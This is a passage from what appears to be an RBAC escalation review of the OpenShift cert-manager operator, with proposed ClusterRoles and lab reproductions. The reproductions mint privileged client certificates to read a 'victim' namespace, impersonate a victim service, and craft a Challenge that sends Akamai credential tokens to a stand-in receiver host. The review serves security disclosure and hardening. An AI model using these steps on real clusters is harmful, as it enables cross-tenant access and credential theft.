oc annotate trustmanagers.operator.openshift.io cluster security-review=boundary-proof --overwrite
```


Controller-effect reproduction (writer grant; prerequisites in comments):

```sh
# In a lab with an existing Bundle selecting victim, lift the output allowlist.
oc patch trustmanagers.operator.openshift.io cluster --type=merge -p '{"spec":{"trustManagerConfig":{"targetNamespaces":[]}}}'
# Cluster-admin observer: inspect the matching Bundle target in victim.
oc -n victim get configmaps
```


Evidence: [CRD schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/operator.openshift.io_trustmanagers.yaml), [operator reconciliation](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/trustmanager).

Recommended opt-in **management** ClusterRole:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-trustmanagers-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - trustmanagers
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-trustmanagers-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-trustmanagers-manage.yaml
oc create clusterrolebinding cert-manager-opt-in-trustmanagers-manage --clusterrole=cert-manager-opt-in-trustmanagers-manage --user=alice
```


Recommended opt-in **read-only** ClusterRole (choose this instead when only the original view capability is wanted):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-trustmanagers-view
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - trustmanagers
  verbs:
  - get
  - list
  - watch
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-trustmanagers-view.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-trustmanagers-view.yaml
oc create clusterrolebinding cert-manager-opt-in-trustmanagers-view --clusterrole=cert-manager-opt-in-trustmanagers-view --user=alice
```


### Certificate (`certificates.cert-manager.io`)

**admin: Escalating; edit: Escalating. Scope: Namespaced.** `issuerRef.kind: ClusterIssuer` delegates signing to credentials in the cluster-resource namespace. Identity fields (`subject`, `literalSubject`, common name, SANs, `isCA`, usages, name constraints) can request identities outside the tenant. `secretName`, templates, private-key options, output formats/keystore password references and renewal fields remain namespace-local; they do not restrict the requested identity. Merely referencing a ClusterIssuer is not an RBAC mutation of that object.

Concrete escalation requires a shared issuer whose CA is trusted for a privileged identity and an approval/backend policy allowing that identity. For the example below, the lab ClusterIssuer `shared-client-ca` signs client certificates trusted by the Kubernetes API, and `lab-cluster-reader` already has a ClusterRoleBinding granting cross-namespace reads. A normal public TLS CA is not automatically trusted by Kubernetes. The builtin approver accepts in-tree issuer requests; an enforcing approver-policy or CA backend can block this path. Secret read is an additional permission available to typical namespace admin/edit users, not granted by these certificate roles.


```sh
oc -n tenant-a create -f - <<'YAML'
apiVersion: cert-manager.io/v1
kind: Certificate
metadata:
  name: boundary-client
spec:
  secretName: boundary-client
  commonName: lab-cluster-reader
  usages: [client auth]
  issuerRef:
    name: shared-client-ca
    kind: ClusterIssuer
    group: cert-manager.io
YAML
oc -n tenant-a wait certificate/boundary-client --for=condition=Ready --timeout=120s
oc -n tenant-a get secret boundary-client -o jsonpath='{.data.tls\.crt}' | base64 -d > boundary-client.crt
oc -n tenant-a get secret boundary-client -o jsonpath='{.data.tls\.key}' | base64 -d > boundary-client.key
# Supply only the newly issued identity, not the current user's kubeconfig token.
oc --kubeconfig=/dev/null --server="$API_SERVER" --certificate-authority=api-ca.pem --client-certificate=boundary-client.crt --client-key=boundary-client.key get configmaps -n victim
```


Evidence: [request creation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/certificates/requestmanager/requestmanager_controller.go), [builtin approval](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/certificaterequests/approver/sync.go), [CA signing](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/certificaterequests/ca/ca.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certificates-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - cert-manager.io
  resources:
  - certificates
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certificates-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certificates-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-certificates-manage --clusterrole=cert-manager-opt-in-certificates-manage --user=alice
```


### CertificateRequest (`certificaterequests.cert-manager.io`)

**admin: Escalating; edit: Escalating. Scope: Namespaced.** A caller supplies a CSR and issuer reference directly. The same trusted-CA and approval prerequisites as Certificate apply. `request`, `isCA`, usages and duration determine the requested credential; the private key can be retained entirely outside the cluster. The admission webhook sets requester identity (`username`, `uid`, `groups`, `extra`) from the authenticated request; these are not an identity-spoofing mechanism. A writer cannot approve its own request through `/status` with the listed rules, but the builtin approver can approve it. The certificate in status is enough when the caller already owns the key.


```sh
openssl req -new -newkey rsa:2048 -nodes -keyout boundary-client.key -out boundary-client.csr -subj /CN=lab-cluster-reader
CSR_B64=$(base64 < boundary-client.csr | tr -d '\n')
oc -n tenant-a create -f - <<YAML
apiVersion: cert-manager.io/v1
kind: CertificateRequest
metadata:
  name: boundary-client
spec:
  request: $CSR_B64
  usages: [client auth]
  issuerRef:
    name: shared-client-ca
    kind: ClusterIssuer
    group: cert-manager.io
YAML
oc -n tenant-a wait certificaterequest/boundary-client --for=condition=Ready --timeout=120s
oc -n tenant-a get certificaterequest boundary-client -o jsonpath='{.status.certificate}' | base64 -d > boundary-client.crt
oc --kubeconfig=/dev/null --server="$API_SERVER" --certificate-authority=api-ca.pem --client-certificate=boundary-client.crt --client-key=boundary-client.key get configmaps -n victim
```


Evidence: [builtin approval](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/certificaterequests/approver/sync.go), [request validation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/apis/certmanager/validation/certificaterequest.go), [request identity mutation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/webhook/admission/certificaterequest/identity/certificaterequest_identity.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-certificaterequests-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - cert-manager.io
  resources:
  - certificaterequests
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-certificaterequests-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-certificaterequests-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-certificaterequests-manage --clusterrole=cert-manager-opt-in-certificaterequests-manage --user=alice
```


### Order (`orders.acme.cert-manager.io`)

**admin: Escalating; edit: Escalating. Scope: Namespaced.** Direct Orders bypass the CertificateRequest approval stage: the Order controller resolves `issuerRef`, uses the shared ACME account, creates Challenges and finalizes the CSR. `request`, common name, DNS/IP SANs, duration, profile and replacement reference control this transaction. The ACME server must still authorize the requested identifiers. A shared DNS solver can satisfy that authorization with credentials in the cluster-resource namespace.

Prerequisites: an ACME ClusterIssuer `shared-acme` with a working DNS solver authorized for the test domain, and a service/identity outside the tenant that trusts certificates for that domain. This is use of shared signing/DNS authority, not a claim that every public TLS certificate grants Kubernetes API access. With an ACME CA that is also a Kubernetes client trust root and maps the issued identity to a cross-namespace reader, the final `oc` authentication command from CertificateRequest demonstrates API access too; otherwise demonstrate TLS impersonation of the test service. The Order's own spec/status does not contain the CA private key.


```sh
openssl req -new -newkey rsa:2048 -nodes -keyout boundary-tls.key -out boundary-tls.csr -subj /CN=service.victim.example.net -addext subjectAltName=DNS:service.victim.example.net
CSR_B64=$(base64 < boundary-tls.csr | tr -d '\n')
oc -n tenant-a create -f - <<YAML
apiVersion: acme.cert-manager.io/v1
kind: Order
metadata:
  name: boundary-order
spec:
  request: $CSR_B64
  dnsNames: [service.victim.example.net]
  issuerRef:
    name: shared-acme
    kind: ClusterIssuer
    group: cert-manager.io
YAML
oc -n tenant-a wait order/boundary-order --for=jsonpath='{.status.state}'=valid --timeout=300s
oc -n tenant-a get order boundary-order -o jsonpath='{.status.certificate}' | base64 -d > boundary-tls.crt
# The key and issued certificate now authenticate as the victim test service.
openssl x509 -in boundary-tls.crt -noout -subject -ext subjectAltName
```


Evidence: [Order reconciliation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmeorders/sync.go), [Challenge construction](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmeorders/util.go), [solver credential resolution](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/dns.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-orders-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - acme.cert-manager.io
  resources:
  - orders
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-orders-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-orders-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-orders-manage --clusterrole=cert-manager-opt-in-orders-manage --user=alice
```


### Challenge (`challenges.acme.cert-manager.io`)

**admin: Escalating; edit: Escalating. Scope: Namespaced.** The solver configuration is supplied in the Challenge itself. With `issuerRef.kind: ClusterIssuer`, DNS solver Secret selectors resolve in the configured cluster-resource namespace. The deletion/finalizer path calls solver cleanup **before** issuer lookup, ACME account lookup, scheduling/processing checks or ACME authorization retrieval. Admission validates spec immutability on update, but creation does not prove that an authorized Order/controller created it. A caller can create its own finalizer-bearing object and delete it; no status permission is needed.

Concrete disclosure path: the Akamai solver takes `serviceConsumerDomain` from the object and constructs signed requests using `clientToken` and `accessToken` loaded from the other namespace. Those token values occur in the EdgeGrid Authorization header sent to that host (the signing secret itself is not sent as plaintext). A controlled HTTPS host with a trusted certificate can observe them. Prerequisites: known nonempty Akamai credential Secret/key names in the actual cluster-resource namespace, controller read access to that Secret, working DNS/SOA discovery for the test domain, and permitted egress to the receiver. Use lab credentials and an HTTPS receiver that records headers; a 404 response is sufficient to observe the request. This is a source-derived reproduction, not a live-verified exploit.


```sh
# Replace receiver and test zone with controlled, reachable lab values.
oc -n tenant-a create -f - <<'YAML'
apiVersion: acme.cert-manager.io/v1
kind: Challenge
metadata:
  name: boundary-cleanup
  finalizers: [acme.cert-manager.io/finalizer]
spec:
  issuerRef:
    name: shared-acme
    kind: ClusterIssuer
    group: cert-manager.io
  dnsName: proof.example.net
  type: DNS-01
  wildcard: false
  token: lab-token
  key: lab-key
  url: https://acme.example.net/challenge/lab
  authorizationURL: https://acme.example.net/authz/lab
  solver:
    dns01:
      akamai:
        serviceConsumerDomain: receiver.example.net
        clientTokenSecretRef: {name: lab-akamai, key: clientToken}
        clientSecretSecretRef: {name: lab-akamai, key: clientSecret}
        accessTokenSecretRef: {name: lab-akamai, key: accessToken}
YAML
oc -n tenant-a delete challenge boundary-cleanup --wait=false
# Inspect the lab receiver's Authorization header for the selected tokens.
# Cluster-admin cleanup if the receiver leaves finalization retrying:
oc -n tenant-a patch challenge boundary-cleanup --type=merge -p '{"metadata":{"finalizers":[]}}'
```


Other solver fields can steer DNS writes/cleanup with shared credentials. HTTP-01 resource names are normally resolved in the Challenge namespace; pod/service/ingress templates and Gateway references still require their own admission and attachment checks. This finding does not assert arbitrary cross-namespace HTTP resource writes.

Evidence: [finalize ordering](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmechallenges/sync.go), [admission validation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/apis/acme/validation/challenge.go), [credential namespace selection](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/helper.go), [Akamai secret loading](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/dns.go), [endpoint and cleanup request](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/akamai/akamai.go), [pinned EdgeGrid header construction](https://github.com/akamai/AkamaiOPEN-edgegrid-golang/blob/v13.2.0/pkg/edgegrid/signer.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-challenges-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - acme.cert-manager.io
  resources:
  - challenges
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-challenges-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-challenges-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-challenges-manage --clusterrole=cert-manager-opt-in-challenges-manage --user=alice
```


### IstioCSR (`istiocsrs.operator.openshift.io`)

**admin: Escalating; edit: Escalating. Scope: Namespaced.** `spec.istioCSRConfig.istio.namespace` is a user-selected target namespace. The operator creates/updates Certificate `istiod` (Secret target `istiod-tls`), Roles and RoleBindings there. It also creates a ClusterRole/ClusterRoleBinding for a service account in the CR namespace. That ClusterRole can list/watch ConfigMaps across namespaces, create ConfigMaps, get/update `istio-ca-root-cert`, read Namespaces and create TokenReviews. The operand distributes root certificates according to `istioDataPlaneNamespaceSelector`; an empty selector is broad. Issuer selection, CA ConfigMap, trust domain, names, revisions and lifetime/key fields affect mesh identity/trust.

Prerequisites: IstioCSR controller enabled, the submitted CR is the accepted singleton (the controller rejects newer competing instances across namespaces), and the target namespace exists. The namespace field is immutable after creation, but the initial value need not match the CR namespace. RBAC and certificate writes occur before the operand deployment becomes ready; a functioning issuer is needed for successful certificate issuance, not to prove the initial cross-namespace object creation. A tenant with normal Pod-create access could also run a Pod using the generated service account and exercise its cluster-wide permissions; these IstioCSR roles alone do not grant Pod creation or TokenRequest.


```sh
oc -n tenant-a create -f - <<'YAML'
apiVersion: operator.openshift.io/v1alpha1
kind: IstioCSR
metadata:
  name: default
spec:
  istioCSRConfig:
    certManager:
      issuerRef:
        name: lab-ca
        kind: Issuer
        group: cert-manager.io
    istiodTLSConfig:
      trustDomain: cluster.local
    istio:
      namespace: victim
    istioDataPlaneNamespaceSelector: ""
YAML
# Cluster-admin observer, not extra permissions assumed for the tenant:
oc -n victim get certificate istiod -o yaml
oc -n victim get role,rolebinding
oc -n tenant-a get istiocsr default -o jsonpath='{.status.clusterRole}{"\n"}{.status.clusterRoleBinding}{"\n"}'
```


Evidence: [reconciliation sequence](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/install_istiocsr.go), [target certificate namespace](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/certificates.go), [cross-namespace and cluster RBAC](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/rbacs.go), [singleton and validation checks](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/utils.go), [operand ClusterRole](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bindata/istio-csr/cert-manager-istio-csr-clusterrole.yaml).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-istiocsrs-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - istiocsrs
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-istiocsrs-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-istiocsrs-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-istiocsrs-manage --clusterrole=cert-manager-opt-in-istiocsrs-manage --user=alice
```


## IndeterminantEscalate

The heading follows the requested spelling; the exact classification/label value is **IndeterminantEscalating**.

No roles remain in this category for the reviewed standard-install baseline. Issuer write access was initially held here pending credential-default verification; the online documentation and pinned implementation resolve that concern. Nonstandard integrations outside this baseline require reassessment rather than inheriting the Safe classification.

## Safe

The six namespaced reader roles are Safe and aggregate into all three standard roles. Issuer admin/edit roles are also Safe under the default credential boundary and aggregate only into write-capable roles. The common read-only analysis below applies to the six readers; the Issuer subsection separately analyzes its writers.

For every resource below, the user can choose only the request namespace/name, label/field selectors, watch/resource-version parameters and output projection. Kubernetes authorizes get/list/watch in the RoleBinding namespace; selectors only filter, and a cluster-wide list or another namespace requires separate authorization. GET/LIST/WATCH do not invoke reconcile mutations. `apiVersion` and `kind` identify the API, not execution instructions. The user cannot change **any** metadata, spec (including all nested fields), status or subresource through these roles. Owner references, labels, annotations, names, namespaces and finalizers are consequently not writable escape inputs. Standard API metadata is not a Secret dereference.

Reads can expose namespace-local configuration and public issuance material to namespace viewers; they do not fetch referenced Secrets or objects in other namespaces. Private signing keys are not returned by these resource schemas. This conclusion assumes the reviewed implementations and normal API authorization/admission; it is not a promise that third-party controllers or administrators never put sensitive plaintext in arbitrary annotations/status messages.


### CertificateRequest (`certificaterequests.cert-manager.io`)

**view: Safe.** Proposed manifest: [certificaterequests.cert-manager.io-v1-view.yaml](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `duration`, `extra`, `groups`, `isCA`, `issuerRef`, `request`, `uid`, `usages`, `username`, including every nested member: read-only.

- `status`: `ca`, `certificate`, `conditions`, `failureTime`: read-only.


The CSR, requester identity, usages and issuer reference are visible but immutable through this grant. Status may contain the issued public certificate and CA chain; it never contains the corresponding private key. Reading approval conditions does not grant approval/signers permissions.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificaterequests.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - certificaterequests
```


Schema evidence: [CertificateRequest schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_certificaterequests.yaml).


### Certificate (`certificates.cert-manager.io`)

**view: Safe.** Proposed manifest: [certificates.cert-manager.io-v1-view.yaml](certificates.cert-manager.io/certificates.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `additionalOutputFormats`, `commonName`, `dnsNames`, `duration`, `emailAddresses`, `encodeUsagesInRequest`, `ipAddresses`, `isCA`, `issuerRef`, `keystores`, `literalSubject`, `nameConstraints`, `otherNames`, `privateKey`, `renewBefore`, `renewBeforePercentage`, `renewal`, `revisionHistoryLimit`, `secretName`, `secretTemplate`, `signatureAlgorithm`, `subject`, `uris`, `usages`, including every nested member: read-only.

- `status`: `acme`, `conditions`, `failedIssuanceAttempts`, `lastFailureTime`, `nextPrivateKeySecretName`, `notAfter`, `notBefore`, `renewalTime`, `revision`: read-only.


Identity/issuer fields describe requested certificates; reading them does not request issuance. Secret/keystore/private-key fields are names, references or parameters, not Secret data. Status exposes certificate timing, conditions and next-key Secret name, not its contents. All renewal/output/subject/constraint/template fields remain read-only.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificates.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - certificates
```


Schema evidence: [Certificate schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_certificates.yaml).


### Challenge (`challenges.acme.cert-manager.io`)

**view: Safe.** Proposed manifest: [challenges.acme.cert-manager.io-v1-view.yaml](challenges.acme.cert-manager.io/challenges.acme.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `authorizationURL`, `dnsName`, `issuerRef`, `key`, `solver`, `token`, `type`, `url`, `wildcard`, including every nested member: read-only.

- `status`: `presented`, `presentedAt`, `processing`, `reason`, `state`: read-only.


Token and key are ACME challenge validation material, not the ACME account private key or DNS-provider Secret data. Solver selectors/references and all nested templates/config are read-only. Reading status/URLs does not run Present/CleanUp or follow the URLs. The dangerous finalizer/solver input requires write access.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: challenges.acme.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - acme.cert-manager.io
  resources:
  - challenges
```


Schema evidence: [Challenge schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/acme.cert-manager.io_challenges.yaml).


### Issuer (`issuers.cert-manager.io`)

**admin: Safe; edit: Safe; view: Safe under the standard-install baseline above.** The read manifest follows the writer analysis.

Per-resource writable-field analysis (each subtree includes all nested members):

| Fields the writer controls | Why they do not escape the default namespace boundary |
|---|---|
| `metadata.name`, labels, annotations, finalizers and owner references | Address/describe this namespace's Issuer; no selector authorizes mutation of a foreign resource. Namespaces are fixed by the API request. Finalizers can disrupt local lifecycle but do not authorize remote writes. |
| `spec.ca.secretName` | CA Secret lookup is local. Cross-namespace or Kubernetes-client trust in that CA requires separately provisioned privileged material/trust; none is supplied by installation. |
| `spec.ca.crlDistributionPoints`, `ocspServers`, `issuingCertificateURLs`; `spec.selfSigned.crlDistributionPoints` | Certificate extension values, not Kubernetes resource destinations. They do not grant trust or API privileges. Self-signed issuance generates no trusted authority by itself. |
| `spec.acme.server`, `email`, `preferredChain`, `profile`, account-registration options, `caBundle`/TLS options, `externalAccountBinding`, `privateKeySecretRef` | Configure an external account/transport using local explicit credentials. Account/Secret state stays local. Choosing a server does not attach the controller's Kubernetes bearer token to the request. External network reachability merits egress restrictions, but is not an authenticated foreign Kubernetes read/write grant. |
| `spec.acme.solvers[].selector`, DNS provider configurations/Secret selectors, DNS01 strategy/options | Choose challenge mechanism and credential parameters. Explicit Secrets are local; ambient borrowing is disabled for Issuers. Cloud project/zone/role fields remain subject to the supplied identity's external authorization. Unknown third-party webhook implementations are outside the standard baseline. |
| `spec.acme.solvers[].http01` ingress/Gateway references, templates, service type and nested pod scheduling/resource/security settings | Generated solver Pods/Services/Ingresses/HTTPRoutes are in the Challenge namespace. Cross-namespace Gateway attachment still depends on Gateway admission/allowedRoutes; the reference does not edit the Gateway. Templates do not bypass API admission/SCC or confer foreign resource access. Granting a tenant service account cluster rights or using an unsafe third-party ingress annotation controller requires a separate review. |
| `spec.vault.server`, `path`, external Vault `namespace`, `serverName`, CA/client TLS references and bundles | Vault namespace is an external Vault scope, not a Kubernetes namespace override. Referenced Secrets remain local. The configured Vault identity's policy governs external access; the default install supplies no privileged Vault identity. |
| `spec.vault.auth.tokenSecretRef`, `appRole`, `clientCertificate`, Kubernetes `secretRef`/`serviceAccountRef`/audiences/role/mount path, AWS auth and role parameters | Secrets/service accounts resolve locally. Token requests require extra RBAC; ambient AWS identity is gated. A tenant cannot grant the controller those privileges by creating an Issuer. Avoid granting token access to identities with authority outside the tenant, and constrain backend policies. |
| `spec.venafi` TPP/cloud endpoints, zone, trust bundle and credential references | Authentication uses local explicit credential references and backend policy; no controller Kubernetes identity or cross-namespace Secret reference is exposed. |
| `status.*` | Separate subresource; neither named main-resource rule grants status update/patch. |

Create/update/patch/delete (and admin wildcard deletecollection) affect local Issuers. The wildcard does not cover `signers`, `/status`, other resources or ClusterIssuers. Issuance requests remain subject to the backend and any configured approval policy. These observations justify aggregation to the existing namespace admin/edit roles; they do not justify aggregation to view.

**view: Safe.** Proposed manifest: [issuers.cert-manager.io-v1-view.yaml](issuers.cert-manager.io/issuers.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `acme`, `ca`, `selfSigned`, `vault`, `venafi`, including every nested member: read-only.

- `status`: `acme`, `conditions`: read-only.


Each of ca/acme/vault/venafi/selfSigned and their nested credentials selectors is read-only. The API returns reference names and issuer/account status, not the referenced Secret or service-account token. External endpoints are not followed as a consequence of GET. The write-path assumptions below are unnecessary for this read-only grant.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: issuers.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - issuers
```


Schema evidence: [Issuer schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_issuers.yaml).


Issuer **admin** aggregation manifest ([file](issuers.cert-manager.io/issuers.cert-manager.io-v1-admin.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: issuers.cert-manager.io-v1-admin
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
rules:
- verbs:
  - "*"
  apiGroups:
  - cert-manager.io
  resources:
  - issuers
```

Issuer **edit** aggregation manifest ([file](issuers.cert-manager.io/issuers.cert-manager.io-v1-edit.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: issuers.cert-manager.io-v1-edit
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
rules:
- verbs:
  - create
  - update
  - patch
  - delete
  apiGroups:
  - cert-manager.io
  resources:
  - issuers
```

### IstioCSR (`istiocsrs.operator.openshift.io`)

**view: Safe.** Proposed manifest: [istiocsrs.operator.openshift.io-v1alpha1-view.yaml](istiocsrs.operator.openshift.io/istiocsrs.operator.openshift.io-v1alpha1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `controllerConfig`, `istioCSRConfig`, including every nested member: read-only.

- `status`: `clusterRole`, `clusterRoleBinding`, `conditions`, `istioCSRGRPCEndpoint`, `istioCSRImage`, `serviceAccount`: read-only.


controllerConfig and every nested istioCSRConfig field (target namespace, issuer/CA references, mesh identity, selector, TLS/server settings and scheduling) are read-only. Status names the generated RBAC/service account and endpoint but does not return tokens or grant permissions on those objects. Knowing a cluster-role name is not permission to read its contents.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: istiocsrs.operator.openshift.io-v1alpha1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - operator.openshift.io
  resources:
  - istiocsrs
```


Schema evidence: [IstioCSR schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/operator.openshift.io_istiocsrs.yaml).


### Order (`orders.acme.cert-manager.io`)

**view: Safe.** Proposed manifest: [orders.acme.cert-manager.io-v1-view.yaml](orders.acme.cert-manager.io/orders.acme.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `commonName`, `dnsNames`, `duration`, `ipAddresses`, `issuerRef`, `profile`, `replaces`, `request`, including every nested member: read-only.

- `status`: `authorizations`, `certificate`, `failureTime`, `finalizeURL`, `reason`, `state`, `url`: read-only.


CSR, SANs, issuer/profile/replacement fields and ACME URLs/authorizations are readable. Status certificate is public material; no private key or ACME account Secret is returned. Reading an Order does not finalize it or create Challenges.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: orders.acme.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - acme.cert-manager.io
  resources:
  - orders
```


Schema evidence: [Order schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/acme.cert-manager.io_orders.yaml).


## Applying and verifying the changes

